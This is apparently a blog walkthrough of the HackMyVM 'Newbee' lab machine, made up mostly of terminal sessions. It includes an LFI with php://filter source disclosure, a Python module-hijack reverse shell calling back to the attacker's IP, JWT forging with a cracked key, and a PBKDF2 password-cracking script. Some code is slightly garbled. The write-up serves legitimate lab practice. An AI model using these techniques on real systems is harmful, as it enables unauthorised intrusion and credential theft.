---
date: 2025-04-26T22:52:20+08:00
title : 'HackMyVM-Newbee'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
[10:50:26] dingtom@192.168.31.187:~ $ gobuster dir -u http://192.168.31.102/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 401,403,404,500 -x php,html,zip
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.31.102/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
[+] Negative Status codes:   404,500,401,403
[+] User Agent:              Mozilla/5.0 (Windows NT 6.2; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/32.0.1667.0 Safari/537.36
[+] Extensions:              html,zip,php
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index.php            (Status: 200) [Size: 18852]
/contact.php          (Status: 200) [Size: 8853]
/about.php            (Status: 200) [Size: 10036]
/blog.php             (Status: 200) [Size: 9782]
/products.php         (Status: 200) [Size: 12163]
/terms.php            (Status: 200) [Size: 6670]
/assets               (Status: 301) [Size: 317] [--> http://192.168.31.102/assets/]
/testimonials.php     (Status: 200) [Size: 7907]
/javascript           (Status: 301) [Size: 321] [--> http://192.168.31.102/javascript/]
/checkout.php         (Status: 200) [Size: 13307]
/secret.php           (Status: 200) [Size: 2187]
Progress: 882236 / 882240 (100.00%)
===============================================================
Finished
===============================================================

[10:52:45] dingtom@192.168.31.187:~ $ curl http://192.168.31.102/
...
<!--Wrong paramter to GET-->

[10:54:09] dingtom@192.168.31.187:~ $ wfuzz --hh 18851 -c -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -u 'http://192.168.31.102/?FUZZ=../../../../../../../../../etc/passwd'
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://192.168.31.102/?FUZZ=../../../../../../../../../etc/passwd
Total requests: 207643

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000001687:   200        376 L    1270 W     18863 Ch    "hack"

[10:56:23] dingtom@192.168.31.187:~ $ curl 'http://192.168.31.102/?hack=../../../../../../../../etc/passwd'
...
<!-- include failed try another file -->

[10:58:59] dingtom@192.168.31.187:~ $ curl 'http://192.168.31.102/?hack=php://filter/read=convert.base64-encode/resource=secret.php' 2>/dev/null| grep '<!-- include' | awk -F '<' '{print $1}' | base64 -d
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>命令行控制台</title>
    <style>
        body {
            background-color: #1e1e1e;
            font-family: Consolas, monospace;
            color: #fff;
            margin: 0;
            padding: 0;
        }

        .console {
            width: 80%;
            margin: 50px auto;
            padding: 20px;
            background-color: #000;
            border-radius: 8px;
            box-shadow: 0 4px 10px rgba(0, 0, 0, 0.5);
            height: 400px;
            overflow-y: auto;
            font-size: 16px;
        }

        .output {
            white-space: pre-wrap;
            margin-bottom: 10px;
        }

        .input-container {
            display: flex;
            align-items: center;
        }

        .input-container .prompt {
            color: #00ff00;
            margin-right: 5px;
        }

        .input-container input {
            background: transparent;
            border: none;
            color: #fff;
            width: 100%;
            padding: 5px;
            font-size: 16px;
            outline: none;
        }

        .input-container input:focus {
            border: 1px solid #00ff00;
        }

        .input-container input::placeholder {
            color: #888;
        }

        .console-footer {
            padding-top: 10px;
            color: #888;
            font-size: 12px;
            text-align: center;
        }
    </style>
</head>
<body>

<div class="console">
    <div class="output" id="output">
        <?php

        if (isset($_COOKIE['AreYouAdmin']) && $_COOKIE['AreYouAdmin'] === 'Yes') {

            if (isset($_GET['command'])) {
                $command = $_GET['command'];
                $output = shell_exec($command);
                echo '<div>\> ' . htmlspecialchars($command) . '</div>';
                echo '<div>' . nl2br(htmlspecialchars($output)) . '</div>';
            }
        } else {
            echo '<div>No permission to execute commands, lacking admin permission.</div>';
        }
        ?>
    </div>

    <div class="input-container">
        <span class="prompt">\></span>
        <form method="get">
            <input type="text" name="command" id="input" placeholder="command..." autocomplete="off">
        </form>
    </div>
</div>

<script>
    const inputField = document.getElementById("input");

    inputField.focus();
</script>

</body>
</html>
```

![截图 1](assets/001.png)

```text
AreYouAdmin:Yes

(remote) www-data@Newbee:/var/www/html/shop$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@Newbee:/var/www/html/shop$ sudo -l
Matching Defaults entries for www-data on Newbee:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, targetpw, use_pty

User www-data may run the following commands on Newbee:
    (debian) NOPASSWD: /usr/bin/python3 /var/www/html/vuln.py

(remote) www-data@Newbee:/var/www/html$ ls -la
total 20
drwxrwxrwx 4 root     root     4096 Mar  8 22:29 .
drwxr-xr-x 3 root     root     4096 Mar  6 00:23 ..
-rw-r--r-- 1 root     root        0 Mar  6 19:02 .htaccess
drwxr-xr-x 3 root     root     4096 Mar  8 07:06 flask
drwxr-xr-x 3 www-data www-data 4096 Mar  7 00:20 shop
-rwxr-xr-x 1 root     root     1086 Mar  8 07:10 vuln.py
(remote) www-data@Newbee:/var/www/html$ cat vuln.py
import random
import time
import math
import string
import datetime

def generate_random_string(length=10):

    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def pointless_computation():

    number = random.randint(1, 1000)
    result = math.sqrt(number) * math.log(number)
    print(f"Calculated math nonsense: sqrt({number}) * log({number}) = {result}")

def simulate_time_wasting():

    now = datetime.datetime.now()
    print(f"Started wasting time at {now}")
```

time.sleep(2)  # 故意睡眠 2 秒

```text
    later = datetime.datetime.now()
    print(f"Finished wasting time at {later}. Time wasted: {later - now}")

def pointless_string_operations():

    rand_str = generate_random_string()
    print(f"Generated random string: {rand_str}")
    reversed_str = rand_str[::-1]
    print(f"Reversed string: {reversed_str}")
    print(f"String length: {len(rand_str)}")

if __name__ == "__main__":
    pointless_computation()
    simulate_time_wasting()
    pointless_string_operations()
    print("All done. The script accomplished nothing useful.")

(remote) www-data@Newbee:/var/www/html$ cat datetime.py
import socket,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.168.31.187",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")

(remote) debian@Newbee:/var/www/html$ id
uid=1000(debian) gid=1000(debian) groups=1000(debian),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev)

(remote) debian@Newbee:/home/debian$ cat user.txt
ed2b1f468c5f915f3f1cf75d7068baae

(remote) debian@Newbee:/home/debian$ cat note.txt
Damn it, I forgot my database password. I heard that Debian is currently building a message board, maybe he can help me
(remote) debian@Newbee:/home/debian$ cat config.php
<?php
$servername = "localhost";
$username = "root";
$password = "


$conn = new mysqli($servername, $username, $password);

............
............
(remote) debian@Newbee:/home/debian$ cd .secret/
(remote) debian@Newbee:/home/debian/.secret$ ls
hint.txt  password.zip
(remote) debian@Newbee:/home/debian/.secret$ ls -la
total 16
drwxr-xr-x 2 root   root   4096 Mar 25 08:02 .
drwx------ 5 debian debian 4096 Mar 25 06:24 ..
-rw-r--r-- 1 root   root     48 Mar 25 07:56 hint.txt
-rw-r--r-- 1 root   root    758 Mar 25 08:00 password.zip
(remote) debian@Newbee:/home/debian/.secret$ cat hint.txt
password is md5(key)

and key is in mysql!!!!!!

(remote) debian@Newbee:/home/debian$ cat .mysql_history
_HiStOrY_V2_
show\040tables;
show\040databases;
select\040*\040from\040user;
use\040user;
select\040*\040from\040user;

(remote) www-data@Newbee:/var/www/html$ ./socatx64 TCP-LISTEN:7000,fork TCP4:127.0.0.1:5000 &
(remote) www-data@Newbee:/var/www/html$ ss -tunlp
Netid                State                 Recv-Q                Send-Q                               Local Address:Port                                Peer Address:Port                Process
udp                  UNCONN                0                     0                                          0.0.0.0:68                                       0.0.0.0:*
tcp                  LISTEN                0                     128                                      127.0.0.1:5000                                     0.0.0.0:*
tcp                  LISTEN                0                     128                                        0.0.0.0:22                                       0.0.0.0:*
tcp                  LISTEN                0                     80                                       127.0.0.1:3306                                     0.0.0.0:*
tcp                  LISTEN                0                     128                                           [::]:22                                          [::]:*
tcp                  LISTEN                0                     511                                              *:80                                             *:*
```

![截图 2](assets/002.png)

有个 /login 的登录页面，我们随便输入点东西进去

就可以登陆

![截图 3](assets/003.png)

```text
[8:21:38] dingtom@192.168.31.187:~ $ john --wordlist=/usr/share/wordlists/rockyou.txt hash
noob             (?)
```

![截图 4](assets/004.png)

```text
[9:42:26] dingtom@192.168.31.187:~/vuln_helper/socat $ jwt_tool -T -S hs256 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IkFTRCIsImV4cCI6MTc0NjExMDM5MX0.9liPoOyfLacB2QlrOPexa0kJHmBj5vqZbojEX7_xaxQ -p noob

        \   \        \         \          \                    \
   \__   |   |  \     |\__    __| \__    __|                    |
         |   |   \    |      |          |       \         \     |
         |        \   |      |          |    __  \     __  \    |
  \      |      _     |      |          |   |     |   |     |   |
   |     |     / \    |      |          |   |     |   |     |   |
\        |    /   \   |      |          |\        |\        |   |
 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
 Version 2.2.7                \______|             @ticarpi

Original JWT:


====================================================================
This option allows you to tamper with the header, contents and
signature of the JWT.
====================================================================

Token header values:
[1] alg = "HS256"
[2] typ = "JWT"
[3] *ADD A VALUE*
[4] *DELETE A VALUE*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 0

Token payload values:
[1] username = "ASD"
[2] exp = 1746110391    ==> TIMESTAMP = 2025-05-01 10:39:51 (UTC)
[3] *ADD A VALUE*
[4] *DELETE A VALUE*
[5] *UPDATE TIMESTAMPS*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 1

Current value of username is: ASD
Please enter new value and hit ENTER
> admin
[1] username = "admin"
[2] exp = 1746110391    ==> TIMESTAMP = 2025-05-01 10:39:51 (UTC)
[3] *ADD A VALUE*
[4] *DELETE A VALUE*
[5] *UPDATE TIMESTAMPS*
[0] Continue to next step

Please select a field number:
(or 0 to Continue)
> 0
jwttool_22c792074b78604600e0eaa1bd6c89d6 - Tampered token - HMAC Signing:
[+] eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwiZXhwIjoxNzQ2MTEwMzkxfQ.qmWB_YHymfipdU7WN2P5YHSq5OfLu6Qe_Fc_uMCLbKE




Mysql account: root:TheStrongestPasswordHYHcreated

(remote) www-data@Newbee:/var/www/html$ mysql -uroot -p
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 5
Server version: 10.11.6-MariaDB-0+deb12u1 Debian 12

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| sys                |
| user               |
+--------------------+
5 rows in set (0.007 sec)

MariaDB [(none)]> use user;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [user]> show tables;
+----------------+
| Tables_in_user |
+----------------+
| user           |
+----------------+
1 row in set (0.001 sec)

MariaDB [user]> select * from user;
+----+----------+--------------------------------------------------------------------------------------------------------------------------+----------------------------------+------------------+
| id | username | passwd                                                                                                                   | salt                             | passwd_hash_algo |
+----+----------+--------------------------------------------------------------------------------------------------------------------------+----------------------------------+------------------+
|  1 | debian   | 2c082e3ff2ca15e3b24f815d70653f0dead09534495069dd140e19adb2d117266cc4b1de8daf55c7c4827a0a5ccf70c6f537ffc4ddc74db4865c41c0 | 8bf3e3452b78544f8bee9400d6936d34 | pbdf2$50500$60   |
+----+----------+--------------------------------------------------------------------------------------------------------------------------+----------------------------------+------------------+
1 row in set (0.005 sec)

import hashlib
import binascii

def pbkdf2_hash(password, salt, iterations=50500, dklen=60):
    hash_value = hashlib.pbkdf2_hmac(
        'sha256',
        password.encode('utf-8'),
        salt,
        iterations,
        dklen
    )
    return hash_value

def find_matching_password(dictionary_file, target_hash, salt, iterations=50500, dklen=60):
    target_hash_bytes = binascii.unhexlify(target_hash)

    with open(dictionary_file, 'r', encoding='utf-8') as file:
        count = 0
        for line in file:
            password = line.strip()
            hash_value = pbkdf2_hash(password, salt, iterations, dklen)
            count += 1AA
```

print(f"正在检查密码 {count}: {password}")

```text
            if hash_value == target_hash_bytes:
                print(f"\nFound password: {password}")
                return password
        print("Password not found.")
        return None

salt = binascii.unhexlify('8bf3e3452b78544f8bee9400d6936d34')
target_hash = '2c082e3ff2ca15e3b24f815d70653f0dead09534495069dd140e19adb2d117266cc4b1de8daf55c7c4827a0a5ccf70c6f537ffc4ddc74db4865c41c0'
dictionary_file = '/usr/share/wordlists/rockyou.txt'
find_matching_password(dictionary_file, target_hash, salt)
```

解密获得解压密码 1qaz2wsx

或者使用 hashcat

```text
❯ echo -n "8bf3e3452b78544f8bee9400d6936d34" |xxd -r -p |base64
i/PjRSt4VE+L7pQA1pNtNA==
❯ echo -n "2c082e3ff2ca15e3b24f815d70653f0dead09534495069dd140e19adb2d117266cc4b1de8daf55c7c4827a0a5ccf70c6f537ffc4ddc74db4865c41c0" |xxd -r -p |base64
LAguP/LKFeOyT4FdcGU/DerQlTRJUGndFA4ZrbLRFyZsxLHeja9Vx8SCegpcz3DG9Tf/xN3HTbSG
XEHA
❯ echo -n "sha256:50500:i/PjRSt4VE+L7pQA1pNtNA==:LAguP/LKFeOyT4FdcGU/DerQlTRJUGndFA4ZrbLRFyZsxLHeja9Vx8SCegpcz3DG9Tf/xN3HTbSGXEHA" >hash
```

使用马赛克还原工具 Depix 进行还原

```text
root:hellofromtheotherside

(remote) www-data@Newbee:/var/www/html$ su
Password:
root@Newbee:/var/www/html# cd
root@Newbee:~# ls
root.txt
root@Newbee:~# cat root.txt
c18b3eff03996f3a203f63733be03d15
```
